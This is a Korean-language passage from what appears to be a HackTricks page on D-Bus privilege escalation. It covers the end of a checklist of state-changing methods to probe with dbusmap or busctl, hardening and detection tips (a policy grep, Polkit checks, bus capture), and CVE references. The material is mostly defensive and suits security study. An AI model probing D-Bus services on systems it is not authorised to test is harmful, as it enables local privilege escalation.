3. 호출 가능한 메서드가 결국 시스템 상태를 변경합니다. 패키지 설치, 사용자/그룹 변경, 부트로더 구성, 장치 프로필 업데이트, 파일 쓰기 또는 직접 명령 실행 등이 이에 해당합니다.

`dbusmap --enable-probes` 또는 직접 `busctl call`을 사용해 메서드 호출이 가능한지 확인한 다음, 서비스의 정책 XML과 Polkit 작업을 살펴 **어떤 주체**를 실제로 인가하는지 파악하세요.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>강화 및 탐지를 위한 빠른 조치

* 누구나 쓸 수 있거나 *송신/수신*을 허용하는 정책을 검색하세요:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* 위험한 메서드에는 Polkit을 적용하세요. *루트* 프록시도 자체 PID가 아닌 *호출자*의 PID를 `polkit_authority_check_authorization_sync()`에 전달해야 합니다.
* 장시간 실행되는 헬퍼의 권한을 낮추세요(버스에 연결한 뒤 `sd_pid_get_owner_uid()`를 사용해 네임스페이스를 전환하세요).
* 서비스를 제거할 수 없다면 최소한 전용 Unix 그룹으로 *범위를 제한*하고 XML 정책에서 접근을 제한하세요.
* 블루팀: 시스템 버스를 `busctl capture > /var/log/dbus_$(date +%F).pcapng`로 캡처하고 Wireshark로 가져와 이상 징후를 탐지하세요.

---

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Ubuntu Desktop의 USBCreator D-Bus 권한 상승](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus 서비스, 권한 없는 모든 사용자에게 구성 변경 허용](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Deepin D-Bus 프록시 서비스의 인증 우회(CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - 위키백과](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - "D-Bus용 Nmap"](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus 문서](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
